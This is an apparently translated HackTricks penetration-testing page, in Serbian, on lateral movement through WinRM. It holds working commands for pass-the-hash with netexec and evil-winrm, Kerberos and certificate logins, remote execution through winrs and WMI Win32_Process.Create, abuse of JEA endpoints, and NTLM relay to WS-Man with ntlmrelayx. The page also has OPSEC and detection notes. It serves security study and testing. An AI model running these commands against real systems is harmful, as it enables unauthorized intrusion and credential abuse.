# WinRM

{{#include ../../banners/hacktricks-training.md}}

WinRM је један од најпогоднијих начина за **латерално кретање** у Windows окружењима јер омогућава удаљену командну шкољку преко **WS-Man/HTTP(S)** без трикова са креирањем SMB сервиса. Ако је на циљном систему доступан **5985/5986** и ваш налог има дозволу за удаљени приступ, често можете веома брзо да пређете од „важећих акредитива“ до „интерактивне шкољке“.

За **набрајање протокола/сервиса**, слушаоце, омогућавање WinRM-а, `Invoke-Command` и општу употребу клијента погледајте:

{{#ref}}
../../network-services-pentesting/5985-5986-pentesting-winrm.md
{{#endref}}

## <span class="translation-source-anchor" id="why-operators-like-winrm"></span>Зашто оператери воле WinRM

- Користи **HTTP/HTTPS** уместо SMB/RPC-а, па често ради тамо где је извршавање у стилу PsExec-а блокирано.
- Уз **Kerberos** избегава се слање поново употребљивих акредитива циљном систему.
- Добро функционише са алатима за **Windows**, **Linux** и **Python** (`winrs`, `evil-winrm`, `pypsrp`, `netexec`).
- Интерактивни пут удаљеног приступа PowerShell-у покреће **`wsmprovhost.exe`** на циљном систему у контексту аутентификованог корисника, што се оперативно разликује од извршавања заснованог на сервисима.

## <span class="translation-source-anchor" id="access-model-and-prerequisites"></span>Модел приступа и предуслови

У пракси, успешно латерално кретање помоћу WinRM-а зависи од **три** ствари:

1. Циљни систем има **WinRM слушалац** (`5985`/`5986`) и правила заштитног зида која дозвољавају приступ.
2. Налог може да се **аутентификује** на крајњој тачки.
3. Налог има дозволу да **отвори сесију удаљеног приступа**.

Уобичајени начини за добијање тог приступа:

- **Локални администратор** на циљном систему.
- Чланство у групи **Remote Management Users** на новијим системима или у групи **WinRMRemoteWMIUsers__** на системима/компонентама које и даље поштују ту групу.
- Изричита права за удаљени приступ делегирана преко локалних безбедносних дескриптора / измена ACL-а за удаљени приступ PowerShell-у.

Ако већ имате контролу над рачунаром са администраторским правима, имајте на уму да можете и да **делегирате WinRM приступ без пуног чланства у администраторској групи** помоћу овде описаних техника:

{{#ref}}
../active-directory-methodology/security-descriptors.md
{{#endref}}

### <span class="translation-source-anchor" id="authentication-gotchas-that-matter-during-lateral-movement"></span>Замке у вези са аутентификацијом важне током латералног кретања

- **Kerberos захтева име хоста/FQDN**. Ако се повежете помоћу IP адресе, клијент обично прелази на **NTLM/Negotiate**.
- У **радној групи** или у граничним случајевима између домена поверења, за NTLM је обично потребан или **HTTPS** или додавање циљног система у **TrustedHosts** на клијенту.
- Када се у радној групи користе **локални налози** преко Negotiate-а, удаљена UAC ограничења могу да онемогуће приступ, осим ако се користи уграђени налог администратора или је постављено `LocalAccountTokenFilterPolicy=1`.
- Удаљени приступ PowerShell-у подразумевано користи **`HTTP/<host>` SPN**. У окружењима у којима је `HTTP/<host>` већ регистрован за неки други сервисни налог, WinRM Kerberos може да откаже уз грешку `0x80090322`; користите SPN са наведеним портом или пређите на **`WSMAN/<host>`** ако тај SPN постоји.<sup>[[3]](#references)</sup>

Ako tokom password spray napada dođete do važećih akreditiva, provera putem WinRM-a često je najbrži način da utvrdite da li omogućavaju pristup ljusci:

{{#ref}}
../active-directory-methodology/password-spraying.md
{{#endref}}

## <span class="translation-source-anchor" id="linux-to-windows-lateral-movement"></span>Lateralno kretanje sa Linuxa na Windows

### <span class="translation-source-anchor" id="netexec--crackmapexec-for-validation-and-one-shot-execution"></span>NetExec / CrackMapExec za proveru i jednokratno izvršavanje

```bash
# Validate creds and execute a simple command
netexec winrm <HOST_FQDN> -u <USER> -p '<PASSWORD>' -x "whoami /all"

# Pass-the-Hash
netexec winrm <HOST_FQDN> -u <USER> -H <NTHASH> -x "hostname"

# PowerShell command instead of cmd.exe
netexec winrm <HOST_FQDN> -u <USER> -H <NTHASH> -X '$PSVersionTable'
```

### <span class="translation-source-anchor" id="evil-winrm-for-interactive-shells"></span>Evil-WinRM za interaktivne ljuske

`evil-winrm` je i dalje najpraktičnija interaktivna opcija sa Linuxa jer podržava **lozinke**, **NT heševe**, **Kerberos tikete**, **klijentske sertifikate**, prenos datoteka i učitavanje PowerShell/.NET koda u memoriju.

```bash
# Password
evil-winrm -i <HOST_FQDN> -u <USER> -p '<PASSWORD>'

# Pass-the-Hash
evil-winrm -i <HOST_FQDN> -u <USER> -H <NTHASH>

# Kerberos using an existing ccache/kirbi
export KRB5CCNAME=./user.ccache
evil-winrm -i <HOST_FQDN> -r <REALM.LOCAL>
```

### <span class="translation-source-anchor" id="kerberos-spn-edge-case-http-vs-wsman"></span>Kerberos granični slučaj sa SPN-om: `HTTP` naspram `WSMAN`

Kada podrazumevani SPN **`HTTP/<host>`** uzrokuje Kerberos greške, pokušajte da zatražite/upotrebite tiket **`WSMAN/<host>`** . Do ovoga dolazi u zaštićenim ili neuobičajenim poslovnim okruženjima gde je `HTTP/<host>` već dodeljen drugom servisnom nalogu.<sup>[[3]](#references)</sup>

```bash
# Example: use a WSMAN ticket instead of the default HTTP SPN
export KRB5CCNAME=administrator@WSMAN_srv01.domain.local@DOMAIN.LOCAL.ccache
evil-winrm -i srv01.domain.local -r DOMAIN.LOCAL --spn WSMAN
```

Ovo je korisno i nakon zloupotrebe **RBCD / S4U** , kada ste konkretno falsifikovali ili zatražili servisni tiket **WSMAN** , a ne generički tiket `HTTP`.

### <span class="translation-source-anchor" id="certificate-based-authentication"></span>Autentifikacija zasnovana na sertifikatu

WinRM podržava i **autentifikaciju klijentskim sertifikatom**, ali sertifikat mora biti mapiran na **lokalni nalog** na ciljnom sistemu. Iz ofanzivne perspektive, ovo je važno kada:

- ste već ukrali/izvezli važeći klijentski sertifikat i privatni ključ mapiran za WinRM;
- ste zloupotrebili **AD CS / Pass-the-Certificate** da biste pribavili sertifikat za principal, a zatim prešli na drugi put autentifikacije;
- radite u okruženjima koja namerno izbegavaju udaljeni pristup zasnovan na lozinkama.

```bash
evil-winrm -i <HOST_FQDN> -S -c user.crt -k user.key
```

WinRM autentifikacija klijentskim sertifikatom mnogo je ređa od autentifikacije lozinkom/hešom/Kerberosom, ali kada postoji, može da omogući **lateralno kretanje bez lozinke** koje opstaje i nakon promene lozinke.

### <span class="translation-source-anchor" id="python--automation-with-pypsrp"></span>Python / automatizacija pomoću `pypsrp`

Ako vam je potrebna automatizacija, a ne operatorska ljuska, `pypsrp` omogućava WinRM/PSRP iz Pythona uz podršku za **NTLM**, **autentifikaciju sertifikatom**, **Kerberos** i **CredSSP** .<sup>[[2]](#references)</sup>

```python
from pypsrp.client import Client

client = Client(
    "srv01.domain.local",
    username="DOMAIN\\user",
    password="Password123!",
    ssl=False,
)
stdout, stderr, rc = client.execute_cmd("whoami /all")
print(stdout, stderr, rc)
```


Ako vam treba preciznija kontrola od one koju nudi omotač visokog nivoa `Client`, API-ji nižeg nivoa `WSMan` + `RunspacePool` korisni su za dva česta operatorska problema:

- forsiranje vrednosti **`WSMAN`** kao Kerberos servisa/SPN-a umesto podrazumevanog očekivanja `HTTP`, koje koriste mnogi PowerShell klijenti;
- povezivanje sa **PSRP krajnjom tačkom koja nije podrazumevana** , kao što je **JEA** / prilagođena konfiguracija sesije umesto `Microsoft.PowerShell`.

```python
from pypsrp.wsman import WSMan
from pypsrp.powershell import PowerShell, RunspacePool

wsman = WSMan(
    "srv01.domain.local",
    auth="kerberos",
    ssl=False,
    negotiate_service="WSMAN",
)

with wsman, RunspacePool(wsman, configuration_name="MyJEAEndpoint") as pool, PowerShell(pool) as ps:
    ps.add_script("whoami; Get-Command")
    output = ps.invoke()
    print(output)
```

### <span class="translation-source-anchor" id="custom-psrp-endpoints-and-jea-matter-during-lateral-movement"></span>Prilagođene PSRP krajnje tačke i JEA važni su tokom lateralnog kretanja

Uspešna WinRM autentifikacija **ne** znači uvek da ćete završiti u podrazumevanoj, neograničenoj krajnjoj tački `Microsoft.PowerShell`. Zrela okruženja mogu da izlažu **prilagođene konfiguracije sesija** ili **JEA** krajnje tačke sa sopstvenim ACL-ovima i ponašanjem pri pokretanju u ime drugog naloga.<sup>[[1]](#references)</sup>

Ako već možete da izvršavate kod na Windows hostu i želite da saznate koje površine za udaljeni pristup postoje, izlistajte registrovane krajnje tačke:

```powershell
Get-PSSessionConfiguration | Select-Object Name, Permission
```

Kada postoji korisna krajnja tačka, navedite je eksplicitno umesto da koristite podrazumevanu ljusku:

```powershell
Enter-PSSession -ComputerName srv01.domain.local -ConfigurationName MyJEAEndpoint
```

Praktične ofanzivne implikacije:

- **Ограничена** крајња тачка и даље може бити довољна за бочно кретање ако излаже баш оне cmdlet-е/функције који су потребни за управљање услугама, приступ датотекама, креирање процеса или произвољно извршавање .NET / спољних команди.
- Улога **погрешно конфигурисаног JEA** је нарочито корисна када излаже опасне команде као што је `Start-Process`, широке џокерске обрасце, добављаче у које је могуће уписивати или прилагођене прокси функције које омогућавају излазак из предвиђених ограничења.
- Крајње тачке засноване на **виртуелним налозима RunAs** или **gMSA** налозима мењају безбедносни контекст у којем се извршавају команде. Конкретно, крајња тачка заснована на gMSA налогу може да обезбеди **мрежни идентитет при другом скоку** , чак и када би на обичној WinRM сесији настао класичан проблем делегирања.

За прилагођену ограничену крајњу тачку, засебно проверите ефективне дозволе за команде и скрипте: кратка листа `Get-Command` сама по себи не доказује да постојећа датотека `.ps1` не може да се покрене. [JEA могућности улоге](https://learn.microsoft.com/en-us/powershell/scripting/security/remoting/jea/role-capabilities) изричито одређују које путање скрипти могу да се позову; друге прилагођене крајње тачке могу да примењују другачија правила сесије. Ако дозвољена скрипта користи сачувани `SecureString` да би направила акредитиве за други хост, блоб направљен без експлицитног кључа користи [Windows DPAPI](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.security/convertfrom-securestring) и за дешифровање му је обично потребан контекст корисника и рачунара који га штити. Пре него што изворни код у који је могуће уписивати или копирани блоб третирате као пут за ескалацију привилегија између хостова, проверите ACL скрипте, дозвољени начин позивања, идентитет за покретање и права акредитива на одредишном систему. Не исписујте заштићену вредност током пасивног набрајања.

За прилагођену JEA функцију која прима путању до датотеке, заједно проверите ACL регистроване крајње тачке, мапирану могућност улоге и ефективни идентитет за покретање. Позивалац може да буде у режиму `NoLanguage`, док тело функције ради у подразумеваном језичком режиму система; виртуелни налог такође може да има локалне администраторске привилегије. Ако функција проверава дозвољени директоријум помоћу сировог префикса низа, а затим чита прослеђену путању, компоненте `..` могу да доведу до путање изван тог директоријума. Граница је разрешена путања у контексту идентитета функције, а не језички режим позиваоца нити привидни префикс. Потврдите доступну функцију и њену проверу коначне путање пре него што читљиву датотеку `.psrc` или `.pssc` третирате као налаз о привилегованом приступу датотекама. Погледајте Microsoft-ова упутства о [могућностима JEA улога](https://learn.microsoft.com/en-us/powershell/scripting/security/remoting/jea/role-capabilities) и [безбедносним разматрањима](https://learn.microsoft.com/en-us/powershell/scripting/security/remoting/jea/security-considerations).

## <span class="translation-source-anchor" id="windows-native-winrm-lateral-movement"></span>Бочно кретање помоћу WinRM-а изворног за Windows

### `winrs.exe`

`winrs.exe` је уграђен алат и користан је када желите **изворно извршавање команди преко WinRM-а** без отварања интерактивне сесије PowerShell даљинског управљања:

```cmd
winrs -r:srv01.domain.local cmd /c whoami
winrs -r:https://srv01.domain.local:5986 -u:DOMAIN\\user -p:Password123! hostname
```

Две заставице се лако забораве, а у пракси су важне:

- `/noprofile` је често неопходан када **главни налог** није локални администратор.
- `/allowdelegate` омогућава удаљеној љусци да користи ваше акредитиве за приступ **трећем хосту** (на пример, када је команди потребан приступ ресурсу `\\fileserver\share`).

```cmd
winrs -r:srv01.domain.local /noprofile cmd /c set
winrs -r:srv01.domain.local /allowdelegate cmd /c dir \\fileserver.domain.local\share
```

У пракси, `winrs.exe` обично покреће удаљени ланац процеса сличан следећем:

```text
svchost.exe (DcomLaunch) -> winrshost.exe -> cmd.exe /c <command>
```

Ово вреди запамтити јер се разликује од извршавања заснованог на услугама и од интерактивних PSRP сесија.

### <span class="translation-source-anchor" id="winrmcmd--ws-man-com-instead-of-powershell-remoting"></span>`winrm.cmd` / WS-Man COM уместо PowerShell даљинског управљања

Можете да извршавате команде и преко **WinRM транспорта** , без `Enter-PSSession`, позивањем WMI класа преко WS-Man-а. Транспорт и даље користи WinRM, док примитив за удаљено извршавање постаје **WMI `Win32_Process.Create`**:

```cmd
winrm invoke Create wmicimv2/Win32_Process @{CommandLine="cmd.exe /c whoami > C:\\Windows\\Temp\\who.txt"} -r:srv01.domain.local
```

Ovaj pristup je koristan kada:

- Opsežno se nadzire PowerShell evidentiranje.
- Želite **WinRM transport** , ali ne i klasičan tok rada sa PS remotingom.
- Pravite ili koristite prilagođene alate zasnovane na COM objektu **`WSMan.Automation`** .

## <span class="translation-source-anchor" id="ntlm-relay-to-winrm-ws-man"></span>NTLM relay na WinRM (WS-Man)

Kada je SMB relay blokiran potpisivanjem, a LDAP relay ograničen, **WS-Man/WinRM** i dalje može biti privlačna meta za relay. Savremeni `ntlmrelayx.py` obuhvata **WinRM relay servere** i može da prosleđuje ka metama **`wsman://`** ili **`winrms://`** .

```bash
# Relay to HTTP WinRM
ntlmrelayx.py -t wsman://srv01.domain.local --no-smb-server -smb2support

# Relay to HTTPS WinRM
ntlmrelayx.py -t winrms://srv01.domain.local --no-smb-server -smb2support
```

Dve praktične napomene:

- Relay je najkorisniji kada meta prihvata **NTLM** i kada relayed principal ima dozvolu da koristi WinRM.
- Noviji Impacket kod posebno obrađuje zahteve **`WSMANIDENTIFY: unauthenticated`** , tako da probe u stilu `Test-WSMan` ne prekidaju tok relay-a.

Za ograničenja višestrukih skokova nakon uspostavljanja prve WinRM sesije, pogledajte:

{{#ref}}
../active-directory-methodology/kerberos-double-hop-problem.md
{{#endref}}

## <span class="translation-source-anchor" id="opsec-and-detection-notes"></span>Napomene o OPSEC-u i detekciji

- **Interaktivni PowerShell remoting** obično pokreće **`wsmprovhost.exe`** na ciljnom sistemu.
- **`winrs.exe`** obično pokreće **`winrshost.exe`** , a zatim traženi podređeni proces.
- Prilagođene **JEA** krajnje tačke mogu izvršavati radnje kao virtuelni nalozi **`WinRM_VA_*`** ili kao konfigurisani **gMSA**, što menja i telemetriju i ponašanje pri drugom skoku u poređenju sa ljuskom u kontekstu običnog korisnika.<sup>[[1]](#references)</sup>
- Očekujte telemetriju **mrežne prijave** , događaje WinRM usluge i PowerShell operativno evidentiranje/evidentiranje blokova skripti ako koristite PSRP umesto sirovog `cmd.exe`.
- Ako vam je potrebna samo jedna komanda, `winrs.exe` ili jednokratno izvršavanje preko WinRM-a mogu biti manje uočljivi od dugotrajne interaktivne remoting sesije.
- Ako je Kerberos dostupan, prednost dajte kombinaciji **FQDN + Kerberos** u odnosu na IP + NTLM da biste smanjili probleme sa poverenjem i nezgodne izmene klijentskog `TrustedHosts`.

## <span class="translation-source-anchor" id="references"></span>Literatura

- [1] [Microsoft: bezbednosna razmatranja za JEA](https://learn.microsoft.com/en-us/powershell/scripting/security/remoting/jea/security-considerations?view=powershell-7.6)
- [2] [README za pypsrp](https://github.com/jborean93/pypsrp)
- [3] [Microsoft: greška `0x80090322` pri povezivanju PowerShell-a sa udaljenim serverom preko WinRM-a](https://learn.microsoft.com/en-us/troubleshoot/windows-server/system-management-components/error-0x80090322-when-connecting-powershell-to-remote-server-via-winrm)


{{#include ../../banners/hacktricks-training.md}}
